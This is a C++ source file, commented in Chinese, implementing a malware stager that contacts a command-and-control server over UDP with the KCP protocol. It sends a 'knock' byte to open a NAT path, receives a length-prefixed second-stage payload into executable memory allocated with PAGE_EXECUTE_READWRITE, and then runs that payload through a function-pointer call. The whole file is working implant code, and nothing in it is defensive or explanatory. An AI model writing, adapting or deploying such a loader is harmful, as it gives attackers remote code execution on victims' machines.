#include "shellcode.h"
#include "ikcp.h"
#include "Common.h"

#define IUINT32 ULONG
// KCP会话ID，客户端和服务器必须保持一致
#define KCP_CONVERSATION_ID 0x11223344

// 一个简单的时钟函数，返回毫秒
// 在Shellcode中，应使用GetTickCount或类似API
IUINT32 iclock() {
    return GetTickCount();
}

/**
 * @brief KCP的底层UDP输出函数
 * @param buf KCP打包好的要发送的数据
 * @param len 数据长度
 * @param kcp KCP实例指针
 * @param user 用户自定义数据，这里我们传入一个sockaddr_in结构体指针
 * @return 成功则返回0
 */
int udp_output_real(const char* buf, int len, ikcpcb* kcp, void* user) {
    SOCKET sock = (SOCKET)kcp->user;
    const sockaddr_in* remote_addr = (const sockaddr_in*)user;

    // 使用sendto将数据发送到指定的服务器地址
    sendto(sock, buf, len, 0, (const sockaddr*)remote_addr, sizeof(*remote_addr));
    return 0;
}

/**
 * @brief 使用KCP over UDP接收第二阶段Payload并执行
 * @param server_ip C2服务器的IP地址
 * @param server_port C2服务器的端口
 */
void KcpStageReceiver(const char* server_ip, unsigned short server_port, PSCENV penv) {
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return; // 初始化失败
    }

    // 1. 创建UDP Socket
    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        WSACleanup();
        return;
    }

    // 2. 设置Socket为非阻塞模式
    // 这是KCP主循环能够正常工作的关键
    u_long mode = 1;
    if (ioctlsocket(sock, FIONBIO, &mode) != 0) {
        closesocket(sock);
        WSACleanup();
        return;
    }

    // 3. 设置服务器地址
    sockaddr_in serv_addr;
    memset(&serv_addr, 0, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(server_port);
    inet_pton(AF_INET, server_ip, &serv_addr.sin_addr);

    // 4. 创建并配置KCP实例
    // 第二个参数 'user' 我们传入socket句柄，方便在output回调中使用
    ikcpcb* kcp = ikcp_create(KCP_CONVERSATION_ID, (void*)sock);
    kcp->output = udp_output_real;

    // 开启极速模式，以应对恶劣网络环境
    // nodelay: 启用 Nagle 算法
    // interval: 内部更新间隔 (10ms)
    // resend: 快速重传触发次数
    // nc: 是否关闭拥塞控制 (0不关闭)
    ikcp_nodelay(kcp, 1, 10, 2, 1);
    ikcp_wndsize(kcp, 128, 128); // 设置最大收发窗口

    // 5. "敲门"：发送一个字节，让服务器知道我们的地址，并打通NAT
    char knock_byte = 'K';
    sendto(sock, &knock_byte, 1, 0, (const sockaddr*)&serv_addr, sizeof(serv_addr));

    // 6. KCP主循环，用于接收数据
    char udp_buffer[1500]; // 用于接收原始UDP包的缓冲区
    bool is_size_received = false;
    IUINT32 payload_size = 0;
    char* execMem = nullptr;
    IUINT32 total_received_bytes = 0;

    while (true) {
        // 必须在循环的开始就调用update，保证其定时执行
        ikcp_update(kcp, iclock());

        // a. 从Socket接收原始UDP数据
        int bytes_read = recvfrom(sock, udp_buffer, sizeof(udp_buffer), 0, NULL, NULL);
        if (bytes_read > 0) {
            // b. 将收到的UDP包喂给KCP进行解析和处理
            ikcp_input(kcp, udp_buffer, bytes_read);
        }

        // c. 尝试从KCP的接收队列中读取有序数据
        if (!is_size_received) {
            // 阶段一：接收4字节的Payload总长度
            int size_read = ikcp_recv(kcp, (char*)&payload_size, sizeof(payload_size));
            if (size_read == sizeof(payload_size)) {
                is_size_received = true;
                // 收到长度后，分配可执行内存
                execMem = (char*)VirtualAlloc(nullptr, payload_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (execMem == nullptr) {
                    break; // 内存分配失败
                }
            }
        }
        else {
            // 阶段二：接收Payload主体
            int payload_read = ikcp_recv(kcp, execMem + total_received_bytes, payload_size - total_received_bytes);
            if (payload_read > 0) {
                total_received_bytes += payload_read;
            }
        }

        // d. 检查是否接收完成
        if (is_size_received && total_received_bytes >= payload_size) {
            break; // 数据接收完成，退出循环
        }

        // 每次循环短暂休眠，避免CPU占用100%
        Sleep(1);
    }

    // 7. 执行Payload
    if (execMem && total_received_bytes >= payload_size) {
        ((void(*)())execMem)();
    }

    // 8. 清理
    if (execMem) {
        VirtualFree(execMem, 0, MEM_RELEASE);
    }
    ikcp_release(kcp);
    closesocket(sock);
    WSACleanup();
}
